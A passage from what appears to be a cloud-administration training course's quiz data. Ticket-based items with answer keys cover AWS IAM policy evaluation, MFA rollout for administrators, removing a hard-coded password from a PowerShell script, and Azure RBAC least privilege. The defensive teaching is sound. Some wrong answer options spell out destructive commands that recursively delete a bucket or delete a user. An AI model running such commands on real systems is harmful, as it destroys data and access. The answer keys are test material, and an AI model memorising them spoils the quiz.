          { id: "c", label: "A role with a one-hour session" },
          { id: "d", label: "A role with a permission policy attached" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a trust policy that lets any account assume the role is a common mistake. Name only who should be trusted.",
      },
      {
        id: "deny-wins",
        kind: "single",
        lesson: 4,
        prompt: "A developer's group policy allows s3:DeleteObject, but a security policy has an explicit deny on it. What happens when they try?",
        options: [
          { id: "a", label: "The request is refused, because an explicit deny always wins over any allow" },
          { id: "b", label: "It succeeds, because the allow was written first" },
          { id: "c", label: "It succeeds, because the group is more specific" },
          { id: "d", label: "It succeeds if they add another allow" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: an explicit deny in any policy overrides every allow, so more allows will not fix it.",
      },
      {
        id: "boundary",
        kind: "single",
        lesson: 4,
        prompt: "A user has a policy allowing s3:* but a permission boundary allowing only s3:Get* and s3:List*. Which is true?",
        options: [
          { id: "a", label: "They can read and list but not delete, because only what both allow applies" },
          { id: "b", label: "The boundary gives them extra permissions" },
          { id: "c", label: "They can do everything in S3" },
          { id: "d", label: "They can do nothing at all" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: a boundary grants nothing. The identity gets only the permissions that both its policies and its boundary allow.",
      },
      {
        id: "evaluation-order",
        kind: "table",
        lesson: 4,
        prompt: "Say what outcome each situation gives.",
        columns: ["Outcome"],
        rows: [
          { id: "s1", label: "No policy mentions the action", cells: [{ id: "s1-c", column: "Outcome" }] },
          { id: "s2", label: "One policy allows it and another explicitly denies it", cells: [{ id: "s2-c", column: "Outcome" }] },
          { id: "s3", label: "An identity policy allows it and nothing denies it", cells: [{ id: "s3-c", column: "Outcome" }] },
        ],
        options: [
          { id: "implicit", label: "Refused (implicit deny)" },
          { id: "explicit", label: "Refused (explicit deny)" },
          { id: "allowed", label: "Allowed" },
          { id: "partial", label: "Allowed only for the first hour" },
        ],
        answer: { "s1-c": "implicit", "s2-c": "explicit", "s3-c": "allowed" },
        explanation:
          "Lesson 4: every request starts as an implicit deny, an allow can override that, and an explicit deny beats every allow.",
      },
      {
        id: "simulate",
        kind: "single",
        lesson: 4,
        prompt: "Which command tests whether ana.silva could delete an object, without changing anything?",
        options: [
          { id: "a", label: "aws iam simulate-principal-policy --policy-source-arn <user-arn> --action-names s3:DeleteObject --resource-arns <bucket-arn>/*" },
          { id: "b", label: "aws s3 rm s3://example-bucket --recursive" },
          { id: "c", label: "aws iam delete-user --user-name ana.silva" },
          { id: "d", label: "aws iam attach-user-policy --user-name ana.silva --policy-arn <arn>" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: simulate-principal-policy tests a policy without risking real changes.",
      },
      {
        id: "identity-center",
        kind: "multi",
        lesson: 5,
        prompt: "Why sign staff in through IAM Identity Center rather than creating an IAM user in every account?",
        options: [
          { id: "one", label: "One place manages access across all the accounts in the organization" },
          { id: "temp", label: "People get temporary credentials through a role created for their permission set" },
          { id: "leave", label: "Removing someone from the group removes their access everywhere" },
          { id: "perm", label: "It gives every person permanent access keys" },
          { id: "noadmin", label: "It means nobody needs a permission set" },
        ],
        answer: ["one", "temp", "leave"],
        explanation:
          "Lesson 5: Identity Center works with AWS Organizations, issues temporary credentials and makes leavers easy to close out.",
      },
      {
        id: "permission-sets",
        kind: "table",
        lesson: 5,
        prompt: "Choose the permission set to assign for each case.",
        columns: ["Permission set"],
        rows: [
          { id: "p1", label: "Developers in the production account (look only)", cells: [{ id: "p1-c", column: "Permission set" }] },
          { id: "p2", label: "Developers in the development account (build and test)", cells: [{ id: "p2-c", column: "Permission set" }] },
        ],
        options: [
          { id: "ro", label: "Read-only" },
          { id: "pu", label: "Power user" },
          { id: "admin", label: "Administrator for everyone" },
          { id: "none", label: "No permission set, use a shared IAM user" },
        ],
        answer: { "p1-c": "ro", "p2-c": "pu" },
        explanation:
          "Lesson 5: assign a user or group to an account with a permission set, matching the access to the account. Do not give everyone an administrator set.",
      },
      {
        id: "sign-in-cli",
        kind: "order",
        lesson: 5,
        prompt: "Put the steps a developer follows to use the command line through single sign-on in order.",
        items: [
          { id: "check", label: "Run aws sts get-caller-identity --profile dev-readonly" },
          { id: "login", label: "Run aws sso login --profile dev-readonly" },
          { id: "config", label: "Run aws configure sso" },
        ],
        answer: ["config", "login", "check"],
        explanation:
          "Lesson 5: set up the profile once, sign in, then confirm who you are.",
      },
      {
        id: "procedure",
        kind: "multi",
        lesson: 5,
        prompt: "Which lines belong in the short sign-in procedure Nina asked for?",
        options: [
          { id: "where", label: "Where to sign in: the AWS access portal" },
          { id: "mfa", label: "Which MFA to use and who to ask when locked out" },
          { id: "groups", label: "Who is in each group and why" },
          { id: "breakglass", label: "How the break-glass sign-in is kept safe for when the identity provider is down" },
          { id: "pw", label: "The root password and access keys" },
        ],
        answer: ["where", "mfa", "groups", "breakglass"],
        explanation:
          "Lesson 5: record where, how and who. Passwords and keys never belong in a procedure.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "multi-factor-authentication-and-conditional-access",
    slug: "require-mfa-for-admins",
    ticket: {
      id: "CHG-3013",
      title: "Require MFA for Administrators",
      priority: "High",
      from: "Hannah Brooks, Operations Director",
      request:
        "After the phishing attempt last week, I want every admin on MFA by Friday. What is the safest way to do that? Please design the policy, the emergency access plan and the rollout, and tell me what could go wrong.",
      requirements: [
        "Target administrator roles first.",
        "Exclude two emergency accounts.",
        "Test in report-only mode before enforcing.",
        "Communicate the change before it happens.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Hannah's note",
        kind: "email",
        body:
          "Subject: Last week's phishing email\n\nHi,\nOne of our admins typed her password into a fake Microsoft sign-in page. We caught it because she reported it, but the password worked from anywhere. I want MFA for all admins by Friday. I do not want us locked out of our own tenant on Friday afternoon, though, and the help desk is two people.\nThanks, Hannah",
      },
      {
        id: "admins",
        title: "Who needs protecting",
        kind: "table",
        body:
          "Account | Role | Sign-in today\nana.silva | Global Administrator | Password only\nkofi.mensah | User Administrator | Password only\nleila.haddad | Helpdesk Administrator | Password only\nsvc-backup | Service account for nightly backup | Password in a script\nbreakglass1, breakglass2 | Not created yet | n/a",
      },
      {
        id: "logs",
        title: "Sign-in log excerpt (last 7 days)",
        kind: "log",
        body:
          "Time (UTC)        User            Client app            Result\n02-12 03:14       ana.silva       Browser               Success\n02-12 03:21       ana.silva       Browser (unusual IP)  Success\n02-12 09:02       kofi.mensah     IMAP                  Success\n02-13 11:40       printer-scan    SMTP (legacy)         Success\n02-13 14:15       leila.haddad    Browser               Success\n\nTwo sign-ins used legacy protocols; one sign-in came from an address the company does not use.",
      },
    ],
    parts: [
      {
        id: "why-mfa",
        kind: "single",
        lesson: 1,
        prompt: "Why did the fake sign-in page give the attacker a working sign-in?",
        options: [
          { id: "a", label: "A password alone is the only proof, and it works from anywhere in the world unless a second factor is checked" },
          { id: "b", label: "The company's password was too short to be accepted" },
          { id: "c", label: "Administrators cannot use MFA" },
          { id: "d", label: "The sign-in page was not on the internet" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: a phished password works from anywhere. MFA means the attacker also needs a second kind of proof, which is why administrators come first.",
      },
      {
        id: "methods-order",
        kind: "order",
        lesson: 2,
        prompt: "Order the methods from strongest to weakest for the administrators.",
        items: [
          { id: "sms", label: "SMS text message code" },
          { id: "fido", label: "FIDO2 security key" },
          { id: "oath", label: "Time-based code from an OATH token" },
          { id: "auth", label: "Authenticator app push with number matching" },
        ],
        answer: ["fido", "auth", "oath", "sms"],
        explanation:
          "Lesson 2: phishing-resistant methods such as FIDO2 keys are strongest, then Authenticator with number matching, then OATH codes that can still be phished, and SMS is weakest because of SIM swapping.",
      },
      {
        id: "admin-method",
        kind: "single",
        lesson: 2,
        prompt: "Which choice best fits Hannah's three admins, given that the attack was phishing?",
        options: [
          { id: "a", label: "FIDO2 security keys, with a second registered method as a backup" },
          { id: "b", label: "SMS codes only, because everyone has a phone" },
          { id: "c", label: "One registered method per admin, to keep it simple" },
          { id: "d", label: "No second factor for admins, with a longer password" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: administrators should move toward phishing-resistant methods, and users should register more than one method so a lost device does not lock them out.",
      },
      {
        id: "policy-design",
        kind: "table",
        lesson: 3,
        prompt: "Fill in the Conditional Access policy for administrators.",
        columns: ["Setting"],
        rows: [
          { id: "r1", label: "Users (assignment)", cells: [{ id: "r1-c", column: "Setting" }] },
          { id: "r2", label: "Exclude", cells: [{ id: "r2-c", column: "Setting" }] },
          { id: "r3", label: "Grant control", cells: [{ id: "r3-c", column: "Setting" }] },
          { id: "r4", label: "Policy state at first", cells: [{ id: "r4-c", column: "Setting" }] },
        ],
        options: [
          { id: "roles", label: "The administrator directory roles" },
          { id: "all", label: "All users, with no exclusions" },
          { id: "bg", label: "The two emergency access accounts" },
          { id: "mfa", label: "Require multifactor authentication" },
          { id: "block", label: "Block access" },
          { id: "report", label: "Report-only" },
          { id: "on", label: "On" },
        ],
        answer: { "r1-c": "roles", "r2-c": "bg", "r3-c": "mfa", "r4-c": "report" },
        explanation:
          "Lesson 3: a policy has assignments and access controls. Target the roles, exclude the emergency accounts, require MFA, and start in report-only mode so you see the effect before enforcing.",
      },
      {
        id: "legacy",
        kind: "single",
        lesson: 3,
        prompt: "The log shows IMAP and SMTP sign-ins. What does that mean for the policy?",
        options: [
          { id: "a", label: "Legacy authentication cannot do MFA, so attackers use it to dodge MFA; check what depends on it, then block it with a policy" },
          { id: "b", label: "MFA will work on IMAP once the policy is on" },
          { id: "c", label: "Nothing, legacy sign-ins are always safe" },
          { id: "d", label: "Delete the printer account immediately without checking" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: legacy protocols cannot answer an MFA prompt. Blocking them is valuable, but check the sign-in logs first so you do not break something the company relies on, such as the scanner.",
      },
      {
        id: "emergency",
        kind: "multi",
        lesson: 5,
        prompt: "Which are right for the two emergency access accounts?",
        options: [
          { id: "cloud", label: "Cloud-only accounts that are not tied to any person" },
          { id: "excluded", label: "Excluded from the Conditional Access policies" },
          { id: "long", label: "Long random passwords kept securely offline" },
          { id: "alert", label: "Monitored, with an alert on any sign-in they make" },
          { id: "daily", label: "Used by the admins for their daily work" },
          { id: "synced", label: "Synced from the on-premises directory so staff know the password" },
        ],
        answer: ["cloud", "excluded", "long", "alert"],
        explanation:
          "Lesson 5: emergency accounts are the way back in if a policy goes wrong. They stay outside Conditional Access, are protected and watched, and are tested every few months, never used day to day.",
      },
      {
        id: "service-account",
        kind: "single",
        lesson: 5,
        prompt: "svc-backup runs a script and cannot answer an MFA prompt. What should the plan say?",
        options: [
          { id: "a", label: "Identify it before enforcement, because service accounts and automation that cannot answer a prompt will break if forgotten" },
          { id: "b", label: "Ignore it; it will adapt" },
          { id: "c", label: "Make it a Global Administrator so the policy covers it" },
          { id: "d", label: "Turn off the policy for all administrators" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: forgetting service accounts and automation is a common cause of an outage. Find them during report-only mode and plan how each will be handled.",
      },
      {
        id: "rollout",
        kind: "order",
        lesson: 5,
        prompt: "Put the rollout steps in a safe order.",
        items: [
          { id: "enforce", label: "Enforce the policy for administrators who have registered their methods" },
          { id: "announce", label: "Tell the admins what changes, when, why and who to ask for help" },
          { id: "create-bg", label: "Create and test the two emergency accounts, and exclude them" },
          { id: "report", label: "Create the policy in report-only mode and review the sign-in logs" },
          { id: "register", label: "Run a registration campaign so each admin registers two methods" },
        ],
        answer: ["create-bg", "report", "announce", "register", "enforce"],
        explanation:
          "Lesson 5: secure a way back in first, test in report-only mode, communicate, get methods registered, and only then enforce, on a day when the help desk can cover it, with a rollback ready.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "service-principals-and-managed-identities",
    slug: "remove-a-password-from-a-script",
    ticket: {
      id: "INC-3014",
      title: "Remove a Password from a Script",
      priority: "High",
      from: "Nina Haas, Security Analyst",
      request:
        "I found a password inside a deployment script on a shared drive. How do we stop doing this? Work out what is wrong, how the script should sign in instead, and what has to happen to the password that was exposed.",
      requirements: [
        "Use the evidence on this page: Nina's note, the script excerpt, the identity settings and the role list.",
        "Complete all six parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Nina's note",
        kind: "email",
        body:
          "Subject: Password in deploy-nightly.ps1\n\nHi,\nWhile checking a shared drive I found deploy-nightly.ps1. It signs in to the storage account that holds the nightly exports with a password written in the file. The script runs on the virtual machine vm-export01 in Azure, and around 40 people can read that drive. The account is a normal service account used by two other jobs as well.\nNina",
      },
      {
        id: "script",
        title: "deploy-nightly.ps1 (excerpt)",
        kind: "log",
        body:
          "$user = \"svc-exports@contoso.example\"\n$password = \"Winter2026!Exports\"\n$secure = ConvertTo-SecureString $password -AsPlainText -Force\n$cred = New-Object PSCredential($user, $secure)\nConnect-AzAccount -Credential $cred\n\n$ctx = New-AzStorageContext -StorageAccountName \"stexports01\" -UseConnectedAccount\nGet-AzStorageBlob -Container \"nightly\" -Context $ctx",
      },
      {
        id: "identity",
        title: "vm-export01 identity settings today",
        kind: "table",
        body:
          "Setting | Value\nSystem-assigned managed identity | Off\nUser-assigned managed identities | None\nWhat the script does with storage | Reads blobs from container \"nightly\" in stexports01",
      },
      {
        id: "roles",
        title: "Roles the team could assign",
        kind: "table",
        body:
          "Role | What it allows\nOwner | Everything, including assigning roles\nContributor | Create and manage all resources, but not assign roles\nStorage Blob Data Reader | Read and list blobs\nStorage Blob Data Contributor | Read, write and delete blobs",
      },
    ],
    parts: [
      {
        id: "problem",
        kind: "single",
        lesson: 1,
        prompt: "What is the main problem with the script, beyond it being untidy?",
        options: [
          { id: "a", label: "A hard-coded credential: anyone who could read the file has the password, so it must be treated as exposed." },
          { id: "b", label: "PowerShell is the wrong language for storage jobs." },
          { id: "c", label: "The script reads from storage instead of writing to it." },
          { id: "d", label: "The password is too short, and a longer one would make the file safe." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: a password written into a script is copied into backups, repositories and chat, and anyone who could read the file has it. A hard-coded password is a security incident, and a longer password in the same file changes nothing.",
      },
      {
        id: "approaches",
        kind: "order",
        lesson: 1,
        prompt: "Put the ways a workload can sign in in order of preference, best first.",
        items: [
          { id: "secret", label: "A secret stored in a vault and rotated" },
          { id: "hardcoded", label: "A password written into the script" },
          { id: "managed", label: "An identity the platform manages for it (a managed identity)" },
          { id: "cert", label: "A certificate" },
        ],
        answer: ["managed", "cert", "secret", "hardcoded"],
        explanation:
          "Lesson 1: prefer an identity the platform manages, then a certificate, then a vaulted and rotated secret. A hard-coded credential is the weakest.",
      },
      {
        id: "identitytype",
        kind: "single",
        lesson: 3,
        prompt: "Only vm-export01 needs this access, and Azure should create, store and rotate the credentials. Which identity fits best?",
        options: [
          { id: "a", label: "A system-assigned managed identity on vm-export01." },
          { id: "b", label: "A new client secret on the existing svc-exports account." },
          { id: "c", label: "An app registration with a secret that never expires." },
          { id: "d", label: "A shared user-assigned identity reused by every VM in the subscription." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a system-assigned managed identity is tied to one resource, is created and deleted with it, and has no password for anyone to find. A shared identity would give every VM the same wide access, and a secret that never expires is the problem again.",
      },
      {
        id: "role",
        kind: "table",
        lesson: 3,
        prompt: "Choose the role to give the identity for each need. Grant only what the job requires.",
        columns: ["Need", "Role"],
        rows: [
          { id: "read", label: "The script only reads blobs in stexports01", cells: [{ id: "read", column: "Role" }] },
          { id: "write", label: "A different job must also upload and delete blobs in stexports01", cells: [{ id: "write", column: "Role" }] },
        ],
        options: [
          { id: "owner", label: "Owner" },
          { id: "contrib", label: "Contributor" },
          { id: "reader", label: "Storage Blob Data Reader" },
          { id: "blobcontrib", label: "Storage Blob Data Contributor" },
        ],
        answer: { read: "reader", write: "blobcontrib" },
        explanation:
          "Lesson 3: a managed identity has no access until you assign a role, and the role should be the narrowest that works. Reading blobs needs Storage Blob Data Reader; uploading and deleting needs Storage Blob Data Contributor. Owner and Contributor are far wider than either job needs.",
      },
      {
        id: "afterchange",
        kind: "multi",
        lesson: 3,
        prompt: "Once the identity is enabled and the role is assigned, which changes make the script safe? Choose all that apply.",
        options: [
          { id: "remove", label: "Delete the password and credential lines, and sign in with Connect-AzAccount -Identity" },
          { id: "scope", label: "Assign the role at the storage account, not the whole subscription" },
          { id: "keep", label: "Leave the old password in a comment in case it is needed later" },
          { id: "owner", label: "Make the identity an Owner so it never hits an authorization error" },
        ],
        answer: ["remove", "scope"],
        explanation:
          "Lesson 3: the script no longer needs a password, so remove it and sign in with the identity. Assign the role at the smallest scope that works. Role assignments can take a few minutes to apply, and a password left in a comment is still exposed.",
      },
      {
        id: "rotate",
        kind: "single",
        lesson: 4,
        prompt: "The old password for svc-exports is still valid and two other jobs use that account. What should happen to it?",
        options: [
          { id: "a", label: "Treat it as exposed: rotate it now, update the two other jobs to read the new value from a vault, and plan to move them to managed identities too." },
          { id: "b", label: "Leave it, because the script no longer uses it." },
          { id: "c", label: "Delete the old password's copy on the shared drive only." },
          { id: "d", label: "Wait until the next scheduled rotation, since nobody has misused it yet." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: rotation happens on a schedule and immediately after any suspected exposure. Fixing the script is not enough while the old password still works. Update the dependent jobs so the rotation does not break them, and keep the new value in a vault, not in code.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "identity-and-access-fundamentals",
    slug: "explain-the-access-model",
    ticket: {
      id: "REQ-3009",
      title: "Explain the Access Model",
      priority: "Normal",
      from: "Priya Nair, Compliance Lead",
      request:
        "Auditors want to know how someone proves who they are and how we decide what they can do in our cloud apps. Please work through the evidence and settle the access model we will describe to them.",
      requirements: [
        "Separate authentication from authorization.",
        "Explain least privilege with two examples.",
        "Describe single sign-on.",
        "Keep it audit-ready.",
      ],
    },
    evidence: [
      {
        id: "email",
        title: "Priya's message",
        kind: "email",
        body:
          "Subject: Audit next month\n\nHi,\nThe auditors will ask how staff sign in to our cloud apps and who can change things. A few items from the incident log worry me: a support technician has Contributor on the whole subscription, one shared admin account is used by the whole platform team, and people keep their old access when they change teams. Please help me describe what we do and what we should fix.\nThanks, Priya",
      },
      {
        id: "log",
        title: "Sign-in and access log excerpt (example data)",
        kind: "log",
        body:
          "09:02 j.okafor  sign-in succeeded (password + authenticator prompt)\n09:03 j.okafor  open rg-shop-dev    ALLOWED (Reader)\n09:04 j.okafor  delete vm-shop-01   DENIED  (no permission)\n09:15 m.lopez   sign-in FAILED (wrong password)\n09:41 svc-deploy  token issued, expires in 1 hour\n10:20 platform-admin  delete rg-shop-test  ALLOWED (Owner, shared account)",
      },
      {
        id: "roles",
        title: "Current role assignments (example data)",
        kind: "table",
        body:
          "Identity | Role | Scope\nSupport technician | Contributor | Whole subscription\nPlatform team (shared) | Owner | Whole subscription\nDeveloper group | Reader | rg-shop-dev\nFinance analyst | Reader | Whole subscription",
      },
    ],
    parts: [
      {
        id: "authn-authz",
        kind: "table",
        lesson: 1,
        prompt: "Look at the log. For each line, pick whether it shows authentication or authorization.",
        columns: ["Layer"],
        rows: [
          { id: "ok", label: "09:02 j.okafor signs in with a password and an authenticator prompt", cells: [{ id: "ok-layer", column: "Layer" }] },
          { id: "denied", label: "09:04 j.okafor is denied when deleting vm-shop-01", cells: [{ id: "denied-layer", column: "Layer" }] },
          { id: "failed", label: "09:15 m.lopez fails to sign in with a wrong password", cells: [{ id: "failed-layer", column: "Layer" }] },
        ],
        options: [
          { id: "authn", label: "Authentication: proving who you are" },
          { id: "authz", label: "Authorization: deciding what you may do" },
          { id: "acct", label: "Accounting: recording what was done" },
        ],
        answer: { "ok-layer": "authn", "denied-layer": "authz", "failed-layer": "authn" },
        explanation:
          "Lesson 1: signing in, or failing to, is authentication. j.okafor proved who they are but has only Reader, so the denied delete is authorization. Fix the two in different places.",
      },
      {
        id: "accounting",
        kind: "single",
        lesson: 1,
        prompt: "The log shows platform-admin deleting a resource group. Why is that a problem for the auditors?",
        options: [
          { id: "a", label: "A shared account means the record cannot say which person did it" },
          { id: "b", label: "Deleting a resource group is never allowed" },
          { id: "c", label: "Authorization always fails for shared accounts" },
          { id: "d", label: "Owner cannot be recorded in logs" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: accounting records who did what and when. One account used by several people hides who acted, so each administrator needs their own identity.",
      },
      {
        id: "mfa",
        kind: "multi",
        lesson: 1,
        prompt: "Which of these count as two or more kinds of proof for multi-factor authentication?",
        options: [
          { id: "pw-phone", label: "A password plus a code from an authenticator app" },
          { id: "pw-key", label: "A password plus a security key" },
          { id: "pw-pin", label: "A password plus a second password" },
          { id: "key-finger", label: "A security key plus a fingerprint" },
        ],
        answer: ["pw-phone", "pw-key", "key-finger"],
        explanation:
          "Lesson 1: MFA combines different kinds of proof: something you know, something you have and something you are. Two passwords are both something you know, so they are one kind.",
      },
      {
        id: "least-privilege",
        kind: "multi",
        lesson: 2,
        prompt: "Which changes to the role table apply least privilege?",
        options: [
          { id: "tech", label: "Give the support technician a role that only restarts virtual machines, on the one resource group they support" },
          { id: "shared", label: "Replace the shared Owner account with a few named administrators" },
          { id: "all-owner", label: "Make every developer Owner so nothing is blocked" },
          { id: "finance", label: "Give the finance analyst Reader only on the resource groups they report on" },
        ],
        answer: ["tech", "shared", "finance"],
        explanation:
          "Lesson 2: least privilege means the narrowest role at the smallest scope, held by identities that can be told apart. Owner for everyone is the opposite.",
      },
      {
        id: "scope-order",
        kind: "order",
        lesson: 2,
        prompt: "Put these scopes in order from the widest to the narrowest.",
        items: [
          { id: "rg", label: "A resource group" },
          { id: "resource", label: "A single resource" },
          { id: "sub", label: "A subscription" },
          { id: "mg", label: "A management group" },
        ],
        answer: ["mg", "sub", "rg", "resource"],
        explanation:
          "Lesson 2: a role assigned at a scope applies to everything below it. Assigning at the resource group is far safer than at the whole subscription.",
      },
      {
        id: "separation",
        kind: "single",
        lesson: 2,
        prompt: "Priya wants a separation of duties example for the auditors. Which one fits?",
        options: [
          { id: "a", label: "One team writes the code and another team approves the release to production" },
          { id: "b", label: "One administrator both creates and approves every change" },
          { id: "c", label: "Everyone shares one password and signs actions in a spreadsheet" },
          { id: "d", label: "The Owner role is given to the whole team" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: separation of duties splits a sensitive task so that no single person, or stolen account, can complete it alone.",
      },
      {
        id: "sso",
        kind: "multi",
        lesson: 3,
        prompt: "Which statements correctly describe single sign-on for the auditors?",
        options: [
          { id: "idp", label: "Staff authenticate once to the identity provider, and each app trusts it" },
          { id: "off", label: "Disabling one directory account cuts off every app that uses SSO" },
          { id: "mfa-once", label: "MFA can be enforced in one place, at the identity provider" },
          { id: "same-pw", label: "It means everyone uses the same password for every app" },
          { id: "local", label: "Apps should keep local passwords as a back-up sign-in" },
        ],
        answer: ["idp", "off", "mfa-once"],
        explanation:
          "Lesson 3: SSO is one sign-in to a protected identity provider, not one shared password. Leftover local passwords are a back door that bypasses it.",
      },
      {
        id: "tokens",
        kind: "table",
        lesson: 4,
        prompt: "The log shows a token issued to svc-deploy. Match each term to what it does.",
        columns: ["Meaning"],
        rows: [
          { id: "oauth", label: "OAuth 2.0", cells: [{ id: "oauth-m", column: "Meaning" }] },
          { id: "oidc", label: "OpenID Connect", cells: [{ id: "oidc-m", column: "Meaning" }] },
          { id: "refresh", label: "Refresh token", cells: [{ id: "refresh-m", column: "Meaning" }] },
        ],
        options: [
          { id: "authz", label: "Delegates limited access and issues access tokens (authorization)" },
          { id: "authn", label: "Adds an ID token that says who signed in (authentication)" },
          { id: "renew", label: "Gets a new access token without signing in again" },
        ],
        answer: { "oauth-m": "authz", "oidc-m": "authn", "refresh-m": "renew" },
        explanation:
          "Lesson 4: OAuth authorizes, OpenID Connect adds authentication on top, and a longer-lived refresh token fetches new short-lived access tokens.",
      },
      {
        id: "token-handling",
        kind: "single",
        lesson: 4,
        prompt: "A colleague wants to paste a working access token into the audit ticket to show how it looks. What should you advise?",
        options: [
          { id: "a", label: "Do not. A valid token is a credential, so show only the expiry time or a redacted example" },
          { id: "b", label: "Go ahead, because tokens expire in an hour anyway" },
          { id: "c", label: "Go ahead, because decoding it proves it is safe" },
          { id: "d", label: "Paste it into a public chat so everyone can check it" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: anyone who holds a valid token can use it, so treat it like a password. The lesson's command prints only when the token expires.",
      },
      {
        id: "perimeter",
        kind: "multi",
        lesson: 5,
        prompt: "Priya asks why identity matters more than the office firewall. Which points are right?",
        options: [
          { id: "internet", label: "Cloud apps are reached over the internet, so network location no longer proves trust" },
          { id: "zt", label: "Zero Trust verifies every request, uses least privilege and assumes breach" },
          { id: "ca", label: "Conditional Access can require MFA or block a sign-in from an unusual place" },
          { id: "fw", label: "A firewall alone fully protects a cloud service" },
          { id: "exempt", label: "Senior staff can safely be exempt from MFA" },
        ],
        answer: ["internet", "zt", "ca"],
        explanation:
          "Lesson 5: with remote work and cloud apps the perimeter is gone, so identity is the control point. The network is one layer, not the only one, and administrators get the strictest rules.",
      },
      {
        id: "audit-fixes",
        kind: "multi",
        lesson: 5,
        prompt: "Which fixes would you put in the audit-ready summary?",
        options: [
          { id: "named", label: "Replace the shared admin account with named accounts that use MFA" },
          { id: "review", label: "Review role assignments regularly and remove access when people change teams" },
          { id: "breakglass", label: "Keep two monitored emergency (break-glass) accounts so a policy mistake cannot lock everyone out" },
          { id: "logs-off", label: "Turn logging off to save money" },
          { id: "sub-contrib", label: "Keep Contributor at subscription scope for the support technician" },
        ],
        answer: ["named", "review", "breakglass"],
        explanation:
          "Lessons 1, 2 and 5: named identities give accounting, reviews stop permissions growing, and break-glass accounts prevent a lock-out. Logs are the evidence an investigation needs, and a subscription-wide Contributor breaks least privilege.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "azure-rbac-roles-and-scopes",
    slug: "fix-excess-permissions",
    ticket: {
      id: "CHG-3011",
      title: "Fix Excess Permissions",
      priority: "High",
      from: "Marcus Webb, IT Manager",
      request:
        "Our security review found too many Owners on the Contoso subscription. Work through the evidence and settle how to reduce access without stopping anyone doing their job.",
      requirements: [
        "Remove unnecessary Owner assignments.",
        "Use the narrowest scope that works.",
        "Use groups, not individuals.",
        "Record every change.",
      ],
    },
    evidence: [
      {
        id: "email",
        title: "Marcus's message",
        kind: "email",
        body:
          "Subject: Security review: Owners\n\nThe review found three people with Owner on the whole subscription. Ana deploys the finance web app and only works in the finance resource group. Ben restarts virtual machines for the help desk. Chen reviews spending and should not change anything. Please fix it, add the new access before you remove the old, and keep a record for the auditors.\nThanks, Marcus",
      },
      {
        id: "assignments",
        title: "Role assignments found (example data)",
        kind: "table",
        body:
          "Who | Role | Scope\nAna Silva (user) | Owner | Subscription\nBen Okoye (user) | Owner | Subscription\nChen Wei (user) | Owner | Subscription\nSG-Auditors (group) | Reader | Subscription",
      },
      {
        id: "note",
        title: "Your own notes",
        kind: "note",
        body:
          "Resource groups: rg-finance, rg-network-prod.\nGroups to create or reuse: SG-Finance-Deployers, SG-Helpdesk, SG-Finance-Managers.\nGive the new access first, then remove Owner.\nA ticket reference goes in every change.",
      },
    ],
    parts: [
      {
        id: "rbac-parts",
        kind: "multi",
        lesson: 1,
        prompt: "Which statements about Azure RBAC are correct?",
        options: [
          { id: "three", label: "A role assignment is made of a security principal, a role definition and a scope" },
          { id: "additive", label: "If someone has two assignments, they get the combined permissions of both" },
          { id: "groups", label: "A principal can be a group, so access can follow team membership" },
          { id: "ga", label: "A Global Administrator automatically manages every subscription resource" },
          { id: "deny", label: "A normal role assignment can deny access that another assignment grants" },
        ],
        answer: ["three", "additive", "groups"],
        explanation:
          "Lesson 1: RBAC is additive and has no deny in a normal assignment. Entra roles such as Global Administrator are separate from Azure roles.",
      },
      {
        id: "list-owners",
        kind: "single",
        lesson: 4,
        prompt: "Which command finds every Owner on the subscription, as a first step?",
        options: [
          { id: "a", label: "az role assignment list --role \"Owner\" --scope /subscriptions/<subscription-id> --output table" },
          { id: "b", label: "az role definition list --name \"Owner\"" },
          { id: "c", label: "az ad user list" },
          { id: "d", label: "az group list" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: role assignment list shows who holds a role at a scope. role definition list shows what the role allows, not who has it.",
      },
      {
        id: "roles-table",
        kind: "table",
        lesson: 2,
        prompt: "Pick the narrowest built-in role that lets each person do their job.",
        columns: ["Role"],
        rows: [
          { id: "ana", label: "Ana deploys and manages finance resources but should not give others access", cells: [{ id: "ana-c", column: "Role" }] },
          { id: "ben", label: "Ben starts and restarts virtual machines only", cells: [{ id: "ben-c", column: "Role" }] },
          { id: "chen", label: "Chen reviews spending and must change nothing", cells: [{ id: "chen-c", column: "Role" }] },
        ],
        options: [
          { id: "contrib", label: "Contributor" },
          { id: "vmc", label: "Virtual Machine Contributor" },
          { id: "cmr", label: "Cost Management Reader" },
          { id: "owner", label: "Owner" },
          { id: "uaa", label: "User Access Administrator" },
        ],
        answer: { "ana-c": "contrib", "ben-c": "vmc", "chen-c": "cmr" },
        explanation:
          "Lesson 2: Contributor manages resources but cannot assign roles. A resource-specific role fits one job, and a reader role lets a manager review spending without changing anything.",
      },
      {
        id: "why-not-owner",
        kind: "single",
        lesson: 2,
        prompt: "Why is Owner on a whole subscription the wrong choice for Ana?",
        options: [
          { id: "a", label: "It includes the right to assign roles to anyone, and applies to everything in the subscription" },
          { id: "b", label: "It cannot create resources" },
          { id: "c", label: "It only works for groups" },
          { id: "d", label: "It stops working after 90 days" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: Owner can grant itself and others anything, so the number of Owners should stay small.",
      },
      {
        id: "scopes-order",
        kind: "order",
        lesson: 3,
        prompt: "Put the four levels of scope in order from broadest to narrowest.",
        items: [
          { id: "rg", label: "Resource group" },
          { id: "res", label: "Resource" },
